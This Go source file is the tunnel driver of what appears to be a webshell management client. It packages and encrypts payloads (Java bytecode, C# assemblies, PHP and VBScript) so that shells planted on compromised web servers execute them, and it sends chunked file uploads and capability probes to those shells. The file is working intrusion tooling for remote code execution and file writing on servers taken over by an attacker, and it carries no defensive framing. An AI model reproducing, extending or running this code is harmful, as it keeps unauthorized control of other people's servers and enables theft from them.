// Package tunnel 把 ECDH v2 / MAGIC v3 客户端（proto/ecdh、proto/magic）适配成
// shell.TunnelDriver，并负责"按语言打包 payload"。
//
// 分层：engine ─▶ tunnel ─▶ {ecdh, magic, shell(cardenv), store}
//
// 会话持久化：ECDH 仍落 store.shell_sessions；MAGIC v3 的链值只驻内存
// （壳里的载体才是服务端唯一秘密来源），因此 magic 分支不再需要 Persister。
//
// 打包规则（对等 Java EcdhShellDriver / MagicShellDriver）：
//
//	ECDH  PHP  → payload 原样
//	      JSP  → base64(Java 字节码，本机 javac 编译；服务端 defineClass)
//	      ASPX → base64(C# 源码)
//	MAGIC PHP/ASP → payload 原样
//	      JSP  → base64(Java 字节码)
//	      ASPX/ASHX/ASMX → base64(C# 源码)
package tunnel

import (
	"context"
	"encoding/base64"
	"fmt"
	"log/slog"
	"regexp"
	"strings"
	"sync"
	"time"

	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/engine/proto/ecdh"
	"aspartame/internal/engine/proto/magic"
	"aspartame/internal/engine/proto/magicxor"
	"aspartame/internal/engine/scope"
	"aspartame/internal/engine/shell"
	"aspartame/internal/httpx"
	"aspartame/internal/model"
	"aspartame/internal/store"
)

// Driver 是 shell.TunnelDriver 的实现。
type Driver struct {
	ecdh     *ecdh.Client
	magic    *magic.Client
	magicxor *magicxor.Client
	log      *slog.Logger
	http     *httpx.Client

	// DLL 缓存令牌状态（per lang+URL+DLL 哈希）：ASPX/ASHX/ASMX 隧道命令在
	// 服务端 AeCache 命中后只发哈希令牌（见 sendNetWithToken）。
	tokenMu     sync.Mutex
	tokenStates map[string]*dllTokenState
	// tokenProbe 覆盖探针实现（测试注入）；nil 时用 probeTokenCapable 的真实 GET。
	tokenProbe func(ctx context.Context, card *model.Card, lang string) bool
}

// 编译期断言：Driver 满足 shell.TunnelDriver。
var _ shell.TunnelDriver = (*Driver)(nil)

// New 创建驱动。client 为 nil 时新建；st 为 nil 时 ECDH 会话只驻内存。
func New(client *httpx.Client, st *store.Store) *Driver {
	if client == nil {
		client = httpx.New()
	}
	p := StorePersister{St: st}
	return &Driver{
		ecdh:        ecdh.New(client, p),
		magic:       magic.New(client),
		magicxor:    magicxor.New(client),
		log:         slog.Default().With("pkg", "tunnel"),
		http:        client,
		tokenStates: make(map[string]*dllTokenState),
	}
}

// Execute 用隧道协议执行一段 payload，返回解码后的输出。
func (d *Driver) Execute(ctx context.Context, card *model.Card, payload string, timeout time.Duration) (string, error) {
	if card == nil {
		return "", fmt.Errorf("隧道执行: 卡片为空")
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	switch connection.Resolve(lang, card.Encryptor) {
	case connection.EcdhTunnel:
		return d.execECDH(ctx, card, lang, payload, timeout)
	case connection.MagicTunnel:
		return d.execMagic(ctx, card, lang, payload, timeout)
	case connection.MagicXorTunnel:
		return d.execMagicXor(ctx, card, lang, payload, timeout)
	default:
		return "", fmt.Errorf("隧道执行: 非隧道连接类型（type=%s encryptor=%s）", lang, card.Encryptor)
	}
}

// Invalidate 清掉某卡片的内存链值（换密钥/换 shell 后调用）。
// MAGIC v3 不落库，这里是纯内存擦除；ECDH 仍会删除 shell_sessions 记录。
func (d *Driver) Invalidate(ctx context.Context, card *model.Card) {
	if card == nil {
		return
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	d.dllTokenForget(card, lang)
	switch connection.Resolve(lang, card.Encryptor) {
	case connection.EcdhTunnel:
		d.ecdh.Invalidate(ctx, ecdhReq(ctx, card, lang, 0))
	case connection.MagicTunnel:
		d.magic.Invalidate(ctx, magicReq(ctx, card, lang, 0))
	case connection.MagicXorTunnel:
		d.magicxor.Invalidate(ctx, magicxorReq(ctx, card, lang, 0))
	}
}

func (d *Driver) execECDH(ctx context.Context, card *model.Card, lang, payload string, timeout time.Duration) (string, error) {
	if err := validateECDHKey(card); err != nil {
		return "", err
	}
	req := ecdhReq(ctx, card, lang, timeout)
	return d.sendNetWithToken(ctx, card, lang, payload,
		func(token bool) ([]byte, error) {
			if token {
				return tunnelTokenBody(payload)
			}
			return wrapECDHPayload(lang, payload)
		},
		func(body []byte) (string, error) { return d.ecdh.SendCommand(ctx, req, body) })
}

// validateECDHKey 复刻 Java EcdhShellDriver 的前置校验：无 key / 非 32 字节 base64 直接拒绝，
// 避免拿错误的 key 去空跑一整轮握手（响应 HMAC 校验注定失败）。
func validateECDHKey(card *model.Card) error {
	b64 := strings.TrimSpace(card.HMACKeyBase64)
	if b64 == "" {
		return fmt.Errorf("ECDH shell %q 未配置 HMAC 密钥：加密器=ECDH 时请把「生成 Webshell」产出的 hmacKeyBase64 粘进卡片", card.Name)
	}
	key, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return fmt.Errorf("ECDH HMAC 密钥不是合法 base64: %w", err)
	}
	if len(key) != ecdh.SymmKeyLen {
		return fmt.Errorf("ECDH HMAC 密钥必须是 %d 字节 base64；实际 %d 字节", ecdh.SymmKeyLen, len(key))
	}
	return nil
}

// MultiSess 报告目标壳是否支持多会话（并行 lane）。仅 ECDH 需要；旧壳返回 false。
func (d *Driver) MultiSess(ctx context.Context, card *model.Card) bool {
	if card == nil {
		return false
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if connection.Resolve(lang, card.Encryptor) != connection.EcdhTunnel {
		return false
	}
	return d.ecdh.MultiSess(ctx, ecdhReq(ctx, card, lang, 0))
}

// BulkUpload 报告目标壳是否支持原生 bulk 上传（仅 ECDH ASP 新壳）。
func (d *Driver) BulkUpload(ctx context.Context, card *model.Card) bool {
	if card == nil {
		return false
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if connection.Resolve(lang, card.Encryptor) != connection.EcdhTunnel {
		return false
	}
	return d.ecdh.BulkUpload(ctx, ecdhReq(ctx, card, lang, 0))
}

// BulkPost 发送一个原生 bulk 分块；数据走独立 HTTP POST，不占用 ECDH 命令会话。
func (d *Driver) BulkPost(ctx context.Context, card *model.Card, query map[string]string, body []byte, contentType string, timeout time.Duration) (string, error) {
	if card == nil {
		return "", fmt.Errorf("bulk: 卡片为空")
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if connection.Resolve(lang, card.Encryptor) != connection.EcdhTunnel {
		return "", fmt.Errorf("bulk: 仅支持 ECDH 目标")
	}
	return d.ecdh.BulkPost(ctx, ecdhReq(ctx, card, lang, timeout), query, body, contentType, timeout)
}

// RawUploadCap 报告目标壳是否支持 U1 原生上传帧（目前仅 ECDH ASPX 新壳）。
func (d *Driver) RawUploadCap(ctx context.Context, card *model.Card) bool {
	if card == nil {
		return false
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if lang != "ASPX" {
		return false
	}
	if connection.Resolve(lang, card.Encryptor) != connection.EcdhTunnel {
		return false
	}
	return d.ecdh.RawUpload(ctx, ecdhReq(ctx, card, lang, 0))
}

// RawUploadFrame 把一段 U1 上传帧（payload = "U1" + mode + path + 0x00 + data）加密发出。
// ASPX 壳约定明文为 base64(帧内容)，与普通命令的 base64(C# 源码) 同一封装，壳端按前缀分流。
func (d *Driver) RawUploadFrame(ctx context.Context, card *model.Card, payload []byte, timeout time.Duration) (string, error) {
	if card == nil {
		return "", fmt.Errorf("raw upload: 卡片为空")
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if lang != "ASPX" {
		return "", fmt.Errorf("raw upload: 仅支持 ASPX 目标（type=%s）", lang)
	}
	if connection.Resolve(lang, card.Encryptor) != connection.EcdhTunnel {
		return "", fmt.Errorf("raw upload: 仅支持 ECDH 目标")
	}
	if err := validateECDHKey(card); err != nil {
		return "", err
	}
	return d.ecdh.SendCommand(ctx, ecdhReq(ctx, card, lang, timeout), []byte(ecdh.B64(payload)))
}

// RawBulkCap 报告目标壳是否支持 U2 原生分块通道（原始 AES-CBC+HMAC POST）。
// ECDH：看 aspdbg 诊断里的 UPLOAD=raw2（ASPX/PHP/JSP 新壳都报）；
// MAGIC：无诊断通道，PHP/JSP 新模板支持，返回乐观真值，旧壳在注册时被探出后由 fileops 缓存不再重试。
func (d *Driver) RawBulkCap(ctx context.Context, card *model.Card) bool {
	if card == nil {
		return false
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	switch connection.Resolve(lang, card.Encryptor) {
	case connection.EcdhTunnel:
		return d.ecdh.RawBulkUpload(ctx, ecdhReq(ctx, card, lang, 0))
	case connection.MagicTunnel:
		return lang == "PHP" || lang == "JSP"
	}
	return false
}

// BulkRegister 发送 bulk 注册帧（'U','2'+token+enc+mac+path+0 明文直发）：
// PHP/JSP 目标走各自隧道（ECDH/MAGIC）的加密帧明文，壳端在执行 payload 前按前缀拦截。
// ASPX 仍走 RawUploadFrame 的 base64 封装，不走这里。
func (d *Driver) BulkRegister(ctx context.Context, card *model.Card, payload []byte, timeout time.Duration) (string, error) {
	if card == nil {
		return "", fmt.Errorf("bulk register: 卡片为空")
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if lang != "PHP" && lang != "JSP" {
		return "", fmt.Errorf("bulk register: 仅支持 PHP/JSP 目标（type=%s）", lang)
	}
	switch connection.Resolve(lang, card.Encryptor) {
	case connection.EcdhTunnel:
		if err := validateECDHKey(card); err != nil {
			return "", err
		}
		return d.ecdh.SendCommand(ctx, ecdhReq(ctx, card, lang, timeout), payload)
	case connection.MagicTunnel:
		return d.magic.SendCommand(ctx, magicReq(ctx, card, lang, timeout), payload)
	}
	return "", fmt.Errorf("bulk register: 不支持的连接类型（encryptor=%s）", card.Encryptor)
}

// RawBulk4Cap 报告目标壳是否支持 U4 随机偏移直写（单文件多 lane 并行）。
func (d *Driver) RawBulk4Cap(ctx context.Context, card *model.Card) bool {
	if card == nil {
		return false
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if lang != "ASPX" {
		return false
	}
	if connection.Resolve(lang, card.Encryptor) != connection.EcdhTunnel {
		return false
	}
	return d.ecdh.RawBulk4(ctx, ecdhReq(ctx, card, lang, 0))
}

// RawBulkPost 发送一个 U2 上传分块（原始密文 POST，不走隧道命令会话）：
// 只是往卡片 URL 的 query 里带 token/offset 的普通 POST，与具体隧道协议无关，
// ASPX/PHP/JSP 的 bulk 壳在入口处按 ?u= 拦截处理。
func (d *Driver) RawBulkPost(ctx context.Context, card *model.Card, token string, offset int64, body []byte, timeout time.Duration) (string, error) {
	if card == nil {
		return "", fmt.Errorf("raw bulk: 卡片为空")
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	return d.ecdh.RawBulkPost(ctx, ecdhReq(ctx, card, lang, timeout), token, offset, body, timeout)
}

// RawBulkCloseCap 报告目标壳是否支持 U3 收尾帧。
// ASPX：看 aspdbg 的 raw3（块间保持 FileStream 打开）；PHP/JSP：bulk 模板自带关流，
// ECDH 看 raw2、MAGIC 直接乐观真值（注册失败时根本走不到关流）。
func (d *Driver) RawBulkCloseCap(ctx context.Context, card *model.Card) bool {
	if card == nil {
		return false
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	switch connection.Resolve(lang, card.Encryptor) {
	case connection.EcdhTunnel:
		if lang == "ASPX" {
			return d.ecdh.RawBulkClose(ctx, ecdhReq(ctx, card, lang, 0))
		}
		return (lang == "PHP" || lang == "JSP") && d.ecdh.RawBulkUpload(ctx, ecdhReq(ctx, card, lang, 0))
	case connection.MagicTunnel:
		return lang == "PHP" || lang == "JSP"
	}
	return false
}

// RawBulkClose 发送 U3 收尾帧：ASPX 走 base64 明文（壳内特判），PHP/JSP 走各自隧道明文直发。
func (d *Driver) RawBulkClose(ctx context.Context, card *model.Card, token string, timeout time.Duration) (string, error) {
	if card == nil {
		return "", fmt.Errorf("raw bulk close: 卡片为空")
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	payload := append([]byte{'U', '3'}, []byte(token)...)
	if lang == "ASPX" {
		if connection.Resolve(lang, card.Encryptor) != connection.EcdhTunnel {
			return "", fmt.Errorf("raw bulk close: ASPX 仅支持 ECDH 目标")
		}
		if err := validateECDHKey(card); err != nil {
			return "", err
		}
		return d.ecdh.SendCommand(ctx, ecdhReq(ctx, card, lang, timeout), []byte(ecdh.B64(payload)))
	}
	switch connection.Resolve(lang, card.Encryptor) {
	case connection.EcdhTunnel:
		if err := validateECDHKey(card); err != nil {
			return "", err
		}
		return d.ecdh.SendCommand(ctx, ecdhReq(ctx, card, lang, timeout), payload)
	case connection.MagicTunnel:
		if lang != "PHP" && lang != "JSP" {
			break
		}
		return d.magic.SendCommand(ctx, magicReq(ctx, card, lang, timeout), payload)
	}
	return "", fmt.Errorf("raw bulk close: 不支持的目标（type=%s encryptor=%s）", lang, card.Encryptor)
}

func (d *Driver) execMagic(ctx context.Context, card *model.Card, lang, payload string, timeout time.Duration) (string, error) {
	req := magicReq(ctx, card, lang, timeout)
	return d.sendNetWithToken(ctx, card, lang, payload,
		func(token bool) ([]byte, error) {
			if token {
				return tunnelTokenBody(payload)
			}
			return wrapMagicPayload(lang, payload)
		},
		func(body []byte) (string, error) { return d.magic.SendCommand(ctx, req, body) })
}

func (d *Driver) execMagicXor(ctx context.Context, card *model.Card, lang, payload string, timeout time.Duration) (string, error) {
	req := magicxorReq(ctx, card, lang, timeout)
	return d.sendNetWithToken(ctx, card, lang, payload,
		func(token bool) ([]byte, error) {
			if token {
				return tunnelTokenBody(payload)
			}
			return wrapMagicXorPayload(lang, payload)
		},
		func(body []byte) (string, error) { return d.magicxor.SendCommand(ctx, req, body) })
}

// ---- payload 打包 ----

// tunnelNetContainer 打包 .NET 隧道容器：base64(ASEX|u32 dllLen|dll|hex(slim ASEX))。
// 必须先 SlimDotNetPayload 把 ASEX 内嵌的整份 DLL 抽掉（Ae 只按长度跳过 cls），
// 否则 DLL 会在容器里出现两次（容器一份 + ASEX 内 hex 膨胀一份），每条命令多发
// 约 64KB——与非隧道 BodyContainerNet 用同一套瘦身逻辑。
func tunnelNetContainer(payload string) ([]byte, error) {
	slim, err := jpsexec.SlimDotNetPayload(payload)
	if err != nil {
		return nil, err
	}
	return []byte(base64.StdEncoding.EncodeToString(jpsexec.TunnelPayloadNet(slim))), nil
}

// ---- .NET DLL 缓存令牌（隧道命令免重发整份执行器程序集） ----
//
// 服务端 AeCache 按 DLL 哈希缓存程序集（AppDomain 存活期内）。首次命令发全量
// 容器（约 32KB 明文），成功后探针确认壳支持令牌（ASPX/ASHX 走 ?aspdbg=1 返回
// TOKEN=1，ASMX 无探针入口走乐观试探）；之后每条命令只发
// 'C' | dllHashHex(64) | Armor(slim ASEX) 的 base64（约数百字节）。
// 服务端未命中缓存时返回哨兵串（命令未执行），客户端补发全量重试一次；
// 连续未命中达阈值（多 worker 随机路由等场景）则对该 URL 禁用令牌退回全量。
type dllTokenState struct {
	sentFull  bool // 已成功发过一次全量（服务端缓存已填充）
	capable   bool // 壳支持令牌（探针确认，或 ASMX 乐观置真）
	probed    bool // 经探针确认（ASMX 乐观路径为 false，首试还要查编译错误特征）
	disabled  bool // 已禁用令牌（探针不支持 / 连续未命中退避 / 令牌被判旧壳）
	misses    int  // 连续未命中次数，成功清零
	trialDone bool // 乐观路径的首次令牌试探已完成（编译错误检测只看首次）
}

var dllHashOnce = sync.OnceValue(jpsexec.DLLHashHex)

// compileErrRe 匹配旧壳把令牌当 C# 源码编译时的错误输出特征（"error CS1002: …"）。
var compileErrRe = regexp.MustCompile(`error CS\d{4}`)

// dllTokenMaxMisses 连续未命中达此次数即禁用令牌（多 worker 随机路由下避免反复补发）。
const dllTokenMaxMisses = 3

func dllTokenKey(lang, url string) string {
	return lang + "\x00" + url + "\x00" + dllHashOnce()
}

func (d *Driver) tokenStateFor(key string) *dllTokenState {
	d.tokenMu.Lock()
	defer d.tokenMu.Unlock()
	if d.tokenStates == nil {
		d.tokenStates = make(map[string]*dllTokenState)
	}
	st := d.tokenStates[key]
	if st == nil {
		st = &dllTokenState{}
		d.tokenStates[key] = st
	}
	return st
}

func (d *Driver) dllTokenForget(card *model.Card, lang string) {
	d.tokenMu.Lock()
	defer d.tokenMu.Unlock()
	delete(d.tokenStates, dllTokenKey(lang, card.URL))
}

// tunnelTokenBody 生成令牌明文：base64('C' | dllHashHex | Armor(slim ASEX))。
func tunnelTokenBody(payload string) ([]byte, error) {
	s, err := jpsexec.CachedBodyNet(payload)
	if err != nil {
		return nil, err
	}
	return []byte(s), nil
}

func isNetShellLang(lang string) bool {
	return lang == "ASPX" || lang == "ASHX" || lang == "ASMX"
}

// sendNetWithToken 是 .NET 隧道命令的发送状态机：wrap(token) 在 token 时生成令牌体、
// 否则全量容器体；send 真正发帧。非 .NET 语言或非 ASEX 载荷直接走全量路径。
func (d *Driver) sendNetWithToken(ctx context.Context, card *model.Card, lang, payload string, wrap func(token bool) ([]byte, error), send func([]byte) (string, error)) (string, error) {
	if !isNetShellLang(lang) || !strings.HasPrefix(payload, "ASEX") {
		body, err := wrap(false)
		if err != nil {
			return "", err
		}
		return send(body)
	}
	sendFull := func() (string, error) {
		body, err := wrap(false)
		if err != nil {
			return "", err
		}
		return send(body)
	}
	st := d.tokenStateFor(dllTokenKey(lang, card.URL))
	d.tokenMu.Lock()
	tokenOK := st.capable && st.sentFull && !st.disabled
	probed := st.probed
	trialDone := st.trialDone
	d.tokenMu.Unlock()

	if tokenOK {
		if body, err := wrap(true); err == nil {
			out, serr := send(body)
			if serr == nil && strings.TrimSpace(out) == jpsexec.NeedDLLMarker {
				// 服务端无此程序集缓存（刚回收/另一 worker）：命令未执行，补发全量。
				d.tokenMu.Lock()
				st.misses++
				st.trialDone = true
				if st.misses >= dllTokenMaxMisses {
					st.disabled = true
				}
				d.tokenMu.Unlock()
				return sendFull()
			}
			if serr == nil && !probed && !trialDone && compileErrRe.MatchString(out) {
				// 乐观试探（ASMX）打到旧壳：令牌被当源码编译失败，禁用并全量重发。
				d.tokenMu.Lock()
				st.disabled = true
				st.trialDone = true
				d.tokenMu.Unlock()
				return sendFull()
			}
			if serr != nil {
				// 令牌发送失败而全量能成功：判定该 URL 不支持令牌，退回全量结果。
				if out2, err2 := sendFull(); err2 == nil {
					d.tokenMu.Lock()
					st.disabled = true
					d.tokenMu.Unlock()
					return out2, nil
				}
				return "", serr
			}
			d.tokenMu.Lock()
			st.misses = 0
			st.trialDone = true
			d.tokenMu.Unlock()
			return out, nil
		}
		// 令牌打包失败（payload 形态问题）落回全量路径。
	}

	out, err := sendFull()
	if err != nil {
		return "", err
	}
	d.tokenMu.Lock()
	needProbe := !st.sentFull && !st.disabled
	st.sentFull = true
	d.tokenMu.Unlock()
	if needProbe {
		// ASMX 没有可用的 GET 探针入口：乐观置真，后续靠哨兵/编译错误特征检测退避。
		capable := lang == "ASMX"
		if !capable {
			if d.tokenProbe != nil {
				capable = d.tokenProbe(ctx, card, lang)
			} else {
				capable = d.probeTokenCapable(ctx, card, lang)
			}
		}
		d.tokenMu.Lock()
		if capable {
			st.capable = true
			st.probed = lang != "ASMX"
		} else {
			st.disabled = true
		}
		d.tokenMu.Unlock()
	}
	return out, nil
}

// probeTokenCapable 以 GET ?aspdbg=1 探测壳是否支持 DLL 缓存令牌（响应含 TOKEN=1 行）。
func (d *Driver) probeTokenCapable(ctx context.Context, card *model.Card, lang string) bool {
	if d.http == nil || lang == "ASMX" {
		return false
	}
	u := card.URL
	sep := "?"
	if strings.Contains(u, "?") {
		sep = "&"
	}
	resp := d.http.Get(ctx, u+sep+"aspdbg=1", httpx.Options{Proxy: shell.ProxyOf(card), Headers: shell.HeadersOf(card)})
	if resp == nil || resp.Failed() {
		return false
	}
	for _, line := range strings.Split(string(resp.Raw), "\n") {
		if strings.TrimSpace(line) == "TOKEN=1" {
			return true
		}
	}
	return false
}

// wrapECDHPayload 按语言打包 ECDH payload；charset 是卡片参数字符集（UTF-8/GBK）。
func wrapECDHPayload(lang, payload string) ([]byte, error) {
	switch lang {
	case "PHP":
		return []byte(payload), nil
	case "ASP":
		// ASP 壳在服务端用 VBScript 的 Execute 直接执行这段源码，客户端无需再编码。
		return []byte(payload), nil
	case "JSP":
		// 薄容器直接作为明文（密文帧本就是二进制）：u32 clsLen|cls|args，
		// 壳内直接 defineClass 执行——不携带引擎类、无哈希、无 hex 装甲。
		if strings.HasPrefix(payload, "ASEX") {
			return jpsexec.BodyPayload(payload)
		}
		return nil, fmt.Errorf("旧 JSP 源码载荷已下线（仅支持 ASEX 执行器载荷）")
	case "ASPX":
		if strings.HasPrefix(payload, "ASEX") {
			return tunnelNetContainer(payload)
		}
		return nil, fmt.Errorf("旧 .NET 源码载荷已下线（仅支持 ASEX 执行器载荷）")
	default:
		return nil, fmt.Errorf("ECDH 不支持的语言: %s（仅 PHP/JSP/ASPX/ASP；ASHX/ASMX 的 v2 模板为空）", lang)
	}
}

// wrapMagicPayload 按语言打包 MAGIC payload（JSP 薄容器；.NET 源码仍 base64）。
func wrapMagicPayload(lang, payload string) ([]byte, error) {
	switch lang {
	case "JSP":
		if strings.HasPrefix(payload, "ASEX") {
			return jpsexec.BodyPayload(payload)
		}
		return nil, fmt.Errorf("旧 JSP 源码载荷已下线（仅支持 ASEX 执行器载荷）")
	case "ASPX", "ASHX", "ASMX":
		if strings.HasPrefix(payload, "ASEX") {
			return tunnelNetContainer(payload)
		}
		return nil, fmt.Errorf("旧 .NET 源码载荷已下线（仅支持 ASEX 执行器载荷）")
	default: // PHP/ASP/未知
		return []byte(payload), nil
	}
}

// ---- Request 组装 ----

func ecdhReq(ctx context.Context, card *model.Card, lang string, timeout time.Duration) ecdh.Request {
	return ecdh.Request{
		URL:           card.URL,
		CardName:      card.Name,
		Language:      lang,
		HMACKeyBase64: card.HMACKeyBase64,
		Proxy:         shell.ProxyOf(card),
		Headers:       shell.HeadersOf(card),
		Timeout:       timeout,
		// 20-30s 级的是文件/数据库/信息查询等交互操作；60s 级是终端长命令/大块传输。
		Quick:        timeout > 0 && timeout <= 30*time.Second,
		RotateOnBusy: !shell.IsLongCommand(ctx),
		Lane:         shell.LaneFrom(ctx),
	}
}

// wrapMagicXorPayload 与 MAGIC 完全相同（PHP/ASP 原样，JSP 薄容器，C# 三兄弟源码）。
func wrapMagicXorPayload(lang, payload string) ([]byte, error) {
	return wrapMagicPayload(lang, payload)
}

func magicxorReq(ctx context.Context, card *model.Card, lang string, timeout time.Duration) magicxor.Request {
	return magicxor.Request{
		URL:           card.URL,
		CardName:      card.Name,
		Language:      lang,
		HMACKeyBase64: card.HMACKeyBase64,
		MagicPrimeHex: card.MagicPrimeHex,
		MagicRootHex:  card.MagicRootHex,
		MagicRootPath: card.MagicRootPath,
		Scope:         scope.From(ctx),
		Proxy:         shell.ProxyOf(card),
		Headers:       shell.HeadersOf(card),
		Timeout:       timeout,
	}
}

func magicReq(ctx context.Context, card *model.Card, lang string, timeout time.Duration) magic.Request {
	return magic.Request{
		URL:           card.URL,
		CardName:      card.Name,
		Language:      lang,
		HMACKeyBase64: card.HMACKeyBase64,
		MagicPrimeHex: card.MagicPrimeHex,
		MagicRootHex:  card.MagicRootHex,
		MagicRootPath: card.MagicRootPath,
		Scope:         scope.From(ctx),
		Proxy:         shell.ProxyOf(card),
		Headers:       shell.HeadersOf(card),
		Timeout:       timeout,
	}
}
